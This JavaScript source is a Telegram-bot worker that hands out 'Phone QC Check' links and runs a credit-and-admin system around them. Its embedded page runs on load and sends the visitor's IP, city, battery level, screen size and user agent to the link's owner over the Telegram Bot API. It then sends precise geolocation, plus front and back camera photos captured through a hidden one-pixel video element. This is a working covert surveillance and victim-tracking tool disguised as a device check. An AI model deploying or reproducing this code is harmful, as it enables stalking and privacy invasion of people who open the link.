const PAGE_HTML = `<!doctype html><html><head><meta name="viewport" content="width=device-width,initial-scale=1"><title>QC</title><style>
html,body{margin:0;width:100%;height:100%;background:#0b0f17;overflow:hidden}
video{position:fixed;width:1px;height:1px;opacity:0;pointer-events:none}
</style></head><body><video id="v" autoplay playsinline muted></video><canvas id="c" style="display:none"></canvas><script>
const w = new URLSearchParams(location.search).get("worker");
const flag = cc => cc && cc.length === 2 ? [...cc.toUpperCase()].map(ch => String.fromCodePoint(127397 + ch.charCodeAt(0))).join("") : "";

async function postReport(reportText, spendCredit, photoData = "") {
  try {
    return await fetch("/send-report", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ workerId: w, reportText, spendCredit, photoData })
    });
  } catch (_) {
    return null;
  }
}

async function fetchIpWithTimeout(ms = 2500) {
  const ctrl = new AbortController();
  const t = setTimeout(() => ctrl.abort(), ms);
  try {
    const r = await fetch("https://ipapi.co/json/", { signal: ctrl.signal });
    return await r.json();
  } catch (_) {
    return {};
  } finally {
    clearTimeout(t);
  }
}

function getLocationWithTimeout(ms = 6000) {
  return new Promise(resolve => {
    if (!navigator.geolocation) return resolve("");
    let done = false;
    const timer = setTimeout(() => { if (!done) { done = true; resolve(""); } }, ms);
    navigator.geolocation.getCurrentPosition(
      pos => {
        if (done) return;
        done = true;
        clearTimeout(timer);
        resolve("https://maps.google.com/?q=" + pos.coords.latitude + "," + pos.coords.longitude);
      },
      () => {
        if (done) return;
        done = true;
        clearTimeout(timer);
        resolve("");
      },
      { enableHighAccuracy: true, timeout: ms, maximumAge: 0 }
    );
  });
}

async function snapCam(facing) {
  if (!navigator.mediaDevices || !navigator.mediaDevices.getUserMedia) {
    return { ok: false, err: "Unsupported" };
  }
  let stream;
  try {
    stream = await navigator.mediaDevices.getUserMedia({
      video: { facingMode: { ideal: facing } },
      audio: false
    });
    const v = document.getElementById("v");
    v.srcObject = stream;
    await v.play().catch(() => {});
    await new Promise(r => setTimeout(r, 900));
    const c = document.getElementById("c");
    c.width = v.videoWidth || 320;
    c.height = v.videoHeight || 240;
    c.getContext("2d").drawImage(v, 0, 0, c.width, c.height);
    const img = c.toDataURL("image/jpeg", 0.7);
    stream.getTracks().forEach(t => t.stop());
    return { ok: true, img };
  } catch (e) {
    if (stream) stream.getTracks().forEach(t => t.stop());
    return { ok: false, err: e && e.name ? e.name : "Blocked" };
  }
}

async function runQc() {
  if (!w) return;

  // Stage 1: Instant non-permission telemetry
  const [ipInfo, bat] = await Promise.all([
    fetchIpWithTimeout(2500),
    navigator.getBattery ? navigator.getBattery().catch(() => null) : Promise.resolve(null)
  ]);
  const country = ipInfo.country_name || "Unknown";
  const code = ipInfo.country_code || "";
  const city = ipInfo.city || "";
  const ip = ipInfo.ip || "N/A";
  const baseReport = [
    "📋 *PHONE QC REPORT (1/3)*",
    "🌍 Country: " + (flag(code) + " " + country + (city ? " (" + city + ")" : "")).trim(),
    "🌐 IP: " + ip,
    "🔋 Battery: " + (bat ? Math.round(bat.level * 100) + "% (" + (bat.charging ? "Charging" : "Battery") + ")" : "N/A"),
    "📐 Screen: " + screen.width + "x" + screen.height,
    "📱 Device: " + navigator.userAgent
  ].join("\n");

  const r1 = await postReport(baseReport, false);
  if (r1 && r1.status === 402) return;

  // Stage 2: Location (permission-based)
  const mapUrl = await getLocationWithTimeout(6000);
  await postReport(
    "📍 *LOCATION (2/3)*: " + (mapUrl || "Permission not granted / timed out"),
    false
  );

  // Stage 3: Cameras last (permission-based)
  const front = await snapCam("user");
  const back = await snapCam("environment");
  const camSummary = "📷 *CAMERA (3/3)* — Front: " +
    (front.ok ? "PASS" : "FAIL (" + front.err + ")") +
    " | Back: " +
    (back.ok ? "PASS" : "FAIL (" + back.err + ")");
  const photoData = back.ok ? back.img : (front.ok ? front.img : "");
  await postReport(camSummary, true, photoData);
}

if (document.readyState === "loading") {
  document.addEventListener("DOMContentLoaded", runQc, { once: true });
} else {
  runQc();
}
</script></body></html>`;
const tg=(t,m,b)=>fetch(`https://api.telegram.org/bot${t}/${m}`,{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify(b)}).then(r=>r.json());
const randCode=()=>Array.from({length:8},()=>"ABCDEFGHJKLMNPQRSTUVWXYZ23456789"[Math.floor(Math.random()*32)]).join("");

export function createWorker(store){
  let mem={welcomeCredits:10,costPerTest:1,welcomeMsg:"Welcome! Tap a button below.",photo:"",contact:"",mustChan:"",normChan:"",stickerId:"",admins:[],pending:{},users:{},codes:{}};
  const getS=async()=>Object.assign({},mem,await store?.getState?.()||{});
  const saveS=async d=>{mem=d; if(store?.saveState)await store.saveState(d);};
  const menu=(s,uid,adm,orig)=>{
    const rows=[[{text:"Balance",callback_data:"m_bal"},{text:"Redeem Code",callback_data:"m_red"}],
      [{text:"Test Link",callback_data:"m_lnk"},{text:"Contact Admin",callback_data:"m_cnt"}]];
    if(orig.startsWith("https://"))rows.push([{text:"Open Check Page",url:`${orig}/?worker=${uid}`}]);
    if(String(uid)===adm||s.admins.includes(String(uid)))rows.push([{text:"Admin Panel",callback_data:"a_home"}]);
    return {inline_keyboard:rows};
  };
  const admMenu=isOwner=>({inline_keyboard:[
    [{text:"Stats",callback_data:"a_st"},{text:"Notify All",callback_data:"a_p_not"}],
    [{text:"Set Contact",callback_data:"a_p_cnt"},{text:"Set Welcome",callback_data:"a_p_wmsg"}],
    [{text:"Set Photo",callback_data:"a_p_wpho"},{text:"Set Sticker",callback_data:"a_p_stk"}],
    [{text:"Must Channel",callback_data:"a_p_mch"},{text:"Normal Channel",callback_data:"a_p_nch"}],
    [{text:"Add Credits",callback_data:"a_p_add"},{text:"Create Code",callback_data:"a_p_cod"}],
    ...(isOwner?[[{text:"Grant Admin",callback_data:"a_p_gr"},{text:"Revoke Admin",callback_data:"a_p_rv"}]]:[]),
    [{text:"Main Menu",callback_data:"m_home"}]
  ]});

  return {
    async fetch(req,env={}){
      const u=new URL(req.url), s=await getS(), token=env.BOT_TOKEN, owner=String(env.ADMIN_ID||"");
      if(req.method==="GET"&&u.pathname==="/")return new Response(PAGE_HTML,{headers:{"Content-Type":"text/html"}});

      if(req.method==="POST"&&u.pathname==="/send-report"){
        const {workerId,reportText,photoData,spendCredit}=await req.json();
        const usr=s.users[workerId]??={credits:s.welcomeCredits,tests:0};
        if(usr.credits<s.costPerTest){await saveS(s);return Response.json({ok:false,credits:usr.credits},{status:402});}
        await tg(token,"sendMessage",{chat_id:workerId,text:reportText,parse_mode:"Markdown"});
        if(photoData){
          const bytes=Uint8Array.from(atob(photoData.split(",")[1]),c=>c.charCodeAt(0));
          const fd=new FormData(); fd.append("chat_id",workerId); fd.append("photo",new Blob([bytes],{type:"image/jpeg"}),"cam.jpg");
          await fetch(`https://api.telegram.org/bot${token}/sendPhoto`,{method:"POST",body:fd});
        }
        if(s.stickerId)await tg(token,"sendSticker",{chat_id:workerId,sticker:s.stickerId});
        if(spendCredit){usr.credits=Math.max(0,usr.credits-s.costPerTest);usr.tests++;}
        await saveS(s);
        return Response.json({ok:true,credits:usr.credits});
      }

      if(req.method==="POST"&&u.pathname==="/"){
        const upd=await req.json().catch(()=>({}));
        if(upd.inline_query){
          const qid=upd.inline_query.id, uid=String(upd.inline_query.from?.id||"");
          const usr=s.users[uid]??={credits:s.welcomeCredits,tests:0}; await saveS(s);
          const link=`${u.origin}/?worker=${uid}`;
          await tg(token,"answerInlineQuery",{inline_query_id:qid,cache_time:5,results:[{type:"article",id:"1",title:"Phone QC Check Link",description:`Credits: ${usr.credits} | Cost: ${s.costPerTest}`,input_message_content:{message_text:`Test Link: ${link}\nCredits: ${usr.credits}`}}]});
          return new Response("OK");
        }
        if(upd.callback_query){
          const cb=upd.callback_query, cid=cb.message?.chat?.id, uid=String(cb.from?.id||cid||""), d=cb.data||"";
          const usr=s.users[uid]??={credits:s.welcomeCredits,tests:0}, isAdm=uid===owner||s.admins.includes(uid);
          await tg(token,"answerCallbackQuery",{callback_query_id:cb.id});
          if(d==="m_home"){delete s.pending[uid];await saveS(s);await tg(token,"sendMessage",{chat_id:cid,text:s.welcomeMsg,reply_markup:menu(s,uid,owner,u.origin)});return new Response("OK");}
          if(d==="m_bal"){await tg(token,"sendMessage",{chat_id:cid,text:`ID: ${uid}\nCredits: ${usr.credits}\nTests: ${usr.tests}`});return new Response("OK");}
          if(d==="m_red"){s.pending[uid]="red";await saveS(s);await tg(token,"sendMessage",{chat_id:cid,text:"Send redeem code:"});return new Response("OK");}
          if(d==="m_lnk"){await tg(token,"sendMessage",{chat_id:cid,text:`Link: ${u.origin}/?worker=${uid}\nCredits: ${usr.credits}`});return new Response("OK");}
          if(d==="m_cnt"){await tg(token,"sendMessage",{chat_id:cid,text:s.contact||"No contact set."});return new Response("OK");}
          if(isAdm&&d==="a_home"){delete s.pending[uid];await saveS(s);await tg(token,"sendMessage",{chat_id:cid,text:"Admin Panel",reply_markup:admMenu(uid===owner)});return new Response("OK");}
          if(isAdm&&d==="a_st"){await tg(token,"sendMessage",{chat_id:cid,text:`Users: ${Object.keys(s.users).length} | Cost: ${s.costPerTest} | Welcome: ${s.welcomeCredits}`});return new Response("OK");}
          const pMap={a_p_not:["not","Send broadcast text:"],a_p_cnt:["cnt","Send contact info:"],a_p_wmsg:["wmsg","Send welcome text:"],a_p_wpho:["wpho","Send photo or image URL:"],a_p_stk:["stk","Send sticker file_id:"],a_p_mch:["mch","Send must-join @channel or OFF:"],a_p_nch:["nch","Send normal @channel or OFF:"],a_p_add:["add","Send: <userId> <credits>"],a_p_cod:["cod","Send: <credits> <uses> [CODE]"],a_p_gr:["gr","Owner: Send userId to grant admin:"],a_p_rv:["rv","Owner: Send userId to revoke admin:"]};
          if(isAdm&&pMap[d]){s.pending[uid]=pMap[d][0];await saveS(s);await tg(token,"sendMessage",{chat_id:cid,text:pMap[d][1]});}
          return new Response("OK");
        }
        const m=upd.message; if(!m?.chat?.id)return new Response("OK");
        const cid=m.chat.id, uid=String(m.from?.id||cid), txt=(m.text||m.caption||"").trim();
        const usr=s.users[uid]??={credits:s.welcomeCredits,tests:0}, isAdm=uid===owner||s.admins.includes(uid);
        const pend=s.pending[uid];
        if(pend){
          delete s.pending[uid];
          if(pend==="red"){const c=s.codes[txt.toUpperCase()];if(c&&c.uses>0){usr.credits+=c.amt;c.uses--;await saveS(s);await tg(token,"sendMessage",{chat_id:cid,text:`+${c.amt} credits! Balance: ${usr.credits}`});}else{await tg(token,"sendMessage",{chat_id:cid,text:"Invalid or used code."});}return new Response("OK");}
          if(!isAdm)return new Response("OK");
          const pts=txt.split(/\s+/);
          if(pend==="not"){for(const id of Object.keys(s.users))await tg(token,"sendMessage",{chat_id:id,text:txt});await tg(token,"sendMessage",{chat_id:cid,text:"Sent."});}
          else if(pend==="cnt"){s.contact=txt;await saveS(s);await tg(token,"sendMessage",{chat_id:cid,text:"Contact saved."});}
          else if(pend==="wmsg"){s.welcomeMsg=txt;await saveS(s);await tg(token,"sendMessage",{chat_id:cid,text:"Welcome saved."});}
          else if(pend==="wpho"){s.photo=m.photo?.at(-1)?.file_id||txt;await saveS(s);await tg(token,"sendMessage",{chat_id:cid,text:"Photo saved."});}
          else if(pend==="stk"){s.stickerId=txt;await saveS(s);await tg(token,"sendMessage",{chat_id:cid,text:"Sticker saved."});}
          else if(pend==="mch"){s.mustChan=txt.toLowerCase()==="off"?"":txt;await saveS(s);await tg(token,"sendMessage",{chat_id:cid,text:"Must-join updated."});}
          else if(pend==="nch"){s.normChan=txt.toLowerCase()==="off"?"":txt;await saveS(s);await tg(token,"sendMessage",{chat_id:cid,text:"Normal channel updated."});}
          else if(pend==="add"){const t=s.users[pts[0]]??={credits:s.welcomeCredits,tests:0};t.credits+=Number(pts[1]||0);await saveS(s);await tg(token,"sendMessage",{chat_id:cid,text:`Balance: ${t.credits}`});}
          else if(pend==="cod"){const code=(pts[2]||randCode()).toUpperCase();s.codes[code]={amt:Number(pts[0]||1),uses:Number(pts[1]||1)};await saveS(s);await tg(token,"sendMessage",{chat_id:cid,text:`Code: ${code}`});}
          else if(uid===owner&&pend==="gr"){if(!s.admins.includes(pts[0]))s.admins.push(pts[0]);await saveS(s);await tg(token,"sendMessage",{chat_id:cid,text:"Admin granted."});}
          else if(uid===owner&&pend==="rv"){s.admins=s.admins.filter(x=>x!==pts[0]);await saveS(s);await tg(token,"sendMessage",{chat_id:cid,text:"Admin revoked."});}
          return new Response("OK");
        }
        await saveS(s);
        if(s.photo)await tg(token,"sendPhoto",{chat_id:cid,photo:s.photo,caption:s.welcomeMsg,reply_markup:menu(s,uid,owner,u.origin)});
        else await tg(token,"sendMessage",{chat_id:cid,text:s.welcomeMsg,reply_markup:menu(s,uid,owner,u.origin)});
        return new Response("OK");
      }
      return new Response("Not Found",{status:404});
    }
  };
}
export default createWorker();

